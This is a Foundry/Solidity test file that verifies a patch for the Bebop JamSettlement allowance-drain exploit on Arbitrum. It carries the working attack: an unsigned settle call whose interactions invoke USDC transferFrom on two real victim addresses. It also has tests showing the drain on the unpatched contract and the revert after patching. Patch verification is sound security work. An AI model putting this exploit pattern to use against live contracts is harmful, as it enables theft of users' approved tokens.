// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.15;

import "forge-std/Test.sol";

// Patch verification for the Bebop JamSettlement interaction drain (Arbitrum, Aug 2025).
//
// The fix (patch/fix.diff): JamInteraction.runInteractions / runInteractionsM refuse an
// interaction whose calldata starts with the transferFrom(address,address,uint256) selector,
// so interactions (and hooks), which run with the settlement as msg.sender, can no longer spend
// an allowance someone granted to the settlement contract. User tokens still come in through
// JamBalanceManager. The patched runtime in patch/runtime/<address>.hex is the patched source
// compiled with the on-chain contract's exact compiler settings, immutables carried over; it is
// built by crypto-training's scripts/build-poc-patch.mjs and is the code the EVM Playground runs
// in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2025-08-Bebop_dex_exp -vv

interface IToken {
    function balanceOf(address) external view returns (uint256);
    function allowance(address, address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
    function transferFrom(address, address, uint256) external returns (bool);
}

/// JamSettlement's real ABI (src/libraries/JamOrder.sol, JamInteraction.sol, JamHooks.sol).
interface IJamSettlement {
    struct JamOrder {
        address taker;
        address receiver;
        uint256 expiry;
        uint256 exclusivityDeadline;
        uint256 nonce;
        address executor;
        uint256 partnerInfo;
        address[] sellTokens;
        address[] buyTokens;
        uint256[] sellAmounts;
        uint256[] buyAmounts;
        bool usingPermit2;
    }

    struct Interaction {
        bool result;
        address to;
        uint256 value;
        bytes data;
    }

    struct HooksDef {
        Interaction[] beforeSettle;
        Interaction[] afterSettle;
    }

    function settle(
        JamOrder calldata order,
        bytes calldata signature,
        Interaction[] calldata interactions,
        bytes memory hooksData,
        address balanceRecipient
    ) external payable;

    function balanceManager() external view returns (address);
}

/// A minimal ERC-20 used as the buy token of the honest swap (the sparse fork state holds
/// no other token balances).
contract TestToken {
    mapping(address => uint256) public balanceOf;

    constructor(address to, uint256 amount) {
        balanceOf[to] = amount;
    }

    function transfer(address to, uint256 amount) external returns (bool) {
        balanceOf[msg.sender] -= amount;
        balanceOf[to] += amount;
        return true;
    }
}

/// A market maker the solver routes through: it is paid in USDC and delivers the buy token.
contract MarketMaker {
    function deliver(address token, address to, uint256 amount) external {
        IToken(token).transfer(to, amount);
    }
}

contract BebopDexPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0xbeb0b0623f66be8ce162ebdfa2ec543a522f4ea6.hex";
    bytes4 constant TRANSFER_FROM_NOT_ALLOWED = bytes4(keccak256("TransferFromNotAllowed()"));
    bytes32 constant SALT = keccak256("Bebop_dex_patch");

    address constant SETTLEMENT = 0xbeb0b0623f66bE8cE162EbDfA2ec543A522F4ea6;
    address constant USDC_TOKEN = 0xaf88d065e77c8cC2239327C5EDb3A432268e5831;
    address constant VICTIM_1 = 0x0c06E0737e81666023bA2a4A10693e93277Cbbf1;
    address constant VICTIM_2 = 0xe7Ee27D53578704825Cddd578cd1f15ea93eb6Fd;
    uint256 constant AMOUNT_1 = 0x4ac2def8f; // 20,068.560783 USDC (victim 1's allowance)
    uint256 constant AMOUNT_2 = 0xf4240; // 1.000000 USDC (victim 2's allowance)

    IToken constant USDC = IToken(USDC_TOKEN);
    IJamSettlement constant JAM = IJamSettlement(SETTLEMENT);

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8547", 367586045 - 1);
        vm.label(SETTLEMENT, "JamSettlement");
        vm.label(USDC_TOKEN, "USDC");
        vm.label(VICTIM_1, "Victim 1");
        vm.label(VICTIM_2, "Victim 2");
    }

    function _applyPatch() internal {
        vm.etch(SETTLEMENT, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// The attack from test/Bebop_dex_exp.sol, unchanged: this contract is taker, receiver,
    /// executor and balance recipient of an empty, unsigned order whose two interactions call
    /// USDC.transferFrom(victim, this, amount).
    function _attack() internal {
        IJamSettlement.JamOrder memory order = IJamSettlement.JamOrder({
            taker: address(this),
            receiver: address(this),
            expiry: 1754987701,
            exclusivityDeadline: 0,
            nonce: 1,
            executor: address(this),
            partnerInfo: 0,
            sellTokens: new address[](0),
            buyTokens: new address[](0),
            sellAmounts: new uint256[](0),
            buyAmounts: new uint256[](0),
            usingPermit2: false
        });
        IJamSettlement.Interaction[] memory interactions = new IJamSettlement.Interaction[](2);
        interactions[0] = IJamSettlement.Interaction({
            result: false,
            to: USDC_TOKEN,
            value: 0,
            data: abi.encodeCall(IToken.transferFrom, (VICTIM_1, address(this), AMOUNT_1))
        });
        interactions[1] = IJamSettlement.Interaction({
            result: false,
            to: USDC_TOKEN,
            value: 0,
            data: abi.encodeCall(IToken.transferFrom, (VICTIM_2, address(this), AMOUNT_2))
        });
        JAM.settle(order, hex"", interactions, hex"", address(this));
    }

    /// Control: the unpatched settlement executes both transferFrom interactions.
    function test_vulnerable_exploitDrainsApprovals() public {
        uint256 v1Before = USDC.balanceOf(VICTIM_1);
        uint256 v2Before = USDC.balanceOf(VICTIM_2);
        uint256 mineBefore = USDC.balanceOf(address(this));
        _attack();
        uint256 gained = USDC.balanceOf(address(this)) - mineBefore;
        emit log_named_decimal_uint("vulnerable: attacker USDC gained", gained, 6);
        assertEq(gained, AMOUNT_1 + AMOUNT_2, "20,069.560783 USDC drained");
        assertEq(v1Before - USDC.balanceOf(VICTIM_1), AMOUNT_1, "victim 1 loss");
        assertEq(v2Before - USDC.balanceOf(VICTIM_2), AMOUNT_2, "victim 2 loss");
    }

    /// The same attack against the patched settlement reverts and nobody loses anything.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 v1Before = USDC.balanceOf(VICTIM_1);
        uint256 v2Before = USDC.balanceOf(VICTIM_2);
        uint256 mineBefore = USDC.balanceOf(address(this));
        emit log_named_decimal_uint("victim 1 USDC allowance to settlement", USDC.allowance(VICTIM_1, SETTLEMENT), 6);
        emit log_named_decimal_uint("victim 2 USDC allowance to settlement", USDC.allowance(VICTIM_2, SETTLEMENT), 6);
        assertGe(USDC.allowance(VICTIM_1, SETTLEMENT), AMOUNT_1, "victim 1's allowance is still live");
        assertGe(USDC.allowance(VICTIM_2, SETTLEMENT), AMOUNT_2, "victim 2's allowance is still live");

        vm.expectRevert(TRANSFER_FROM_NOT_ALLOWED);
        this.attackExternal();

        assertEq(USDC.balanceOf(address(this)), mineBefore, "attacker gains no USDC");
        assertEq(USDC.balanceOf(VICTIM_1), v1Before, "victim 1 keeps its USDC");
        assertEq(USDC.balanceOf(VICTIM_2), v2Before, "victim 2 keeps its USDC");
        emit log_named_decimal_uint("patched: victim 1 USDC balance", USDC.balanceOf(VICTIM_1), 6);
        emit log_named_decimal_uint("patched: attacker USDC gained", USDC.balanceOf(address(this)) - mineBefore, 6);
    }

    function attackExternal() external {
        require(msg.sender == address(this));
        _attack();
    }

    /// Hooks run through runInteractionsM and are just as caller-controlled: they are blocked too.
    function test_patched_hookTransferFromBlocked() public {
        _applyPatch();
        address attacker = makeAddr("attacker");
        IJamSettlement.Interaction[] memory beforeSettle = new IJamSettlement.Interaction[](1);
        beforeSettle[0] = IJamSettlement.Interaction({
            result: false,
            to: USDC_TOKEN,
            value: 0,
            data: abi.encodeCall(IToken.transferFrom, (VICTIM_1, attacker, AMOUNT_1))
        });
        bytes memory hooksData =
            abi.encode(IJamSettlement.HooksDef(beforeSettle, new IJamSettlement.Interaction[](0)));
        IJamSettlement.JamOrder memory order =
            _order(attacker, 7, new address[](0), new uint256[](0), new address[](0), new uint256[](0));

        uint256 v1Before = USDC.balanceOf(VICTIM_1);
        vm.prank(attacker);
        vm.expectRevert(TRANSFER_FROM_NOT_ALLOWED);
        JAM.settle(order, "", new IJamSettlement.Interaction[](0), hooksData, attacker);
        assertEq(USDC.balanceOf(VICTIM_1), v1Before, "hook could not pull USDC");
        assertEq(USDC.balanceOf(attacker), 0);
    }

    /// An honest swap still settles: the taker's USDC comes in through JamBalanceManager, the
    /// solver's interactions pay a market maker with `transfer` and have it deliver the buy
    /// token, and the settlement pays it to the taker.
    function test_patched_swapThroughBalanceManagerStillWorks() public {
        _applyPatch();
        address alice = makeAddr("alice");
        MarketMaker mm = new MarketMaker{salt: SALT}();
        uint256 sellAmount = 100e6; // 100 USDC
        uint256 buyAmount = 1e18;
        TestToken buyToken = new TestToken{salt: SALT}(address(mm), buyAmount);
        vm.prank(VICTIM_1); // a USDC holder funds alice
        USDC.transfer(alice, sellAmount);

        address balanceManager = JAM.balanceManager();
        vm.prank(alice);
        USDC.approve(balanceManager, sellAmount);

        address[] memory sellTokens = new address[](1);
        sellTokens[0] = USDC_TOKEN;
        uint256[] memory sellAmounts = new uint256[](1);
        sellAmounts[0] = sellAmount;
        address[] memory buyTokens = new address[](1);
        buyTokens[0] = address(buyToken);
        uint256[] memory buyAmounts = new uint256[](1);
        buyAmounts[0] = buyAmount;
        IJamSettlement.JamOrder memory order = _order(alice, 1, sellTokens, sellAmounts, buyTokens, buyAmounts);

        IJamSettlement.Interaction[] memory interactions = new IJamSettlement.Interaction[](2);
        interactions[0] = IJamSettlement.Interaction({
            result: true,
            to: USDC_TOKEN,
            value: 0,
            data: abi.encodeCall(IToken.transfer, (address(mm), sellAmount))
        });
        interactions[1] = IJamSettlement.Interaction({
            result: true,
            to: address(mm),
            value: 0,
            data: abi.encodeCall(MarketMaker.deliver, (address(buyToken), SETTLEMENT, buyAmount))
        });

        uint256 jamUsdcBefore = USDC.balanceOf(SETTLEMENT);
        vm.prank(alice); // the taker settles her own order (no signature needed)
        JAM.settle(order, "", interactions, "", SETTLEMENT);

        assertEq(USDC.balanceOf(alice), 0, "alice sold her USDC");
        assertEq(buyToken.balanceOf(alice), buyAmount, "alice received the buy token");
        assertEq(USDC.balanceOf(address(mm)), sellAmount, "market maker was paid");
        assertEq(USDC.balanceOf(SETTLEMENT), jamUsdcBefore, "settlement keeps nothing");
        emit log_named_decimal_uint("patched swap: alice buy token", buyToken.balanceOf(alice), 18);
        emit log_named_decimal_uint("patched swap: market maker USDC", USDC.balanceOf(address(mm)), 6);
    }

    function _order(
        address taker,
        uint256 nonce,
        address[] memory sellTokens,
        uint256[] memory sellAmounts,
        address[] memory buyTokens,
        uint256[] memory buyAmounts
    ) internal view returns (IJamSettlement.JamOrder memory order) {
        order.taker = taker;
        order.receiver = taker;
        order.expiry = block.timestamp + 60;
        order.nonce = nonce;
        order.executor = taker;
        order.sellTokens = sellTokens;
        order.buyTokens = buyTokens;
        order.sellAmounts = sellAmounts;
        order.buyAmounts = buyAmounts;
    }
}
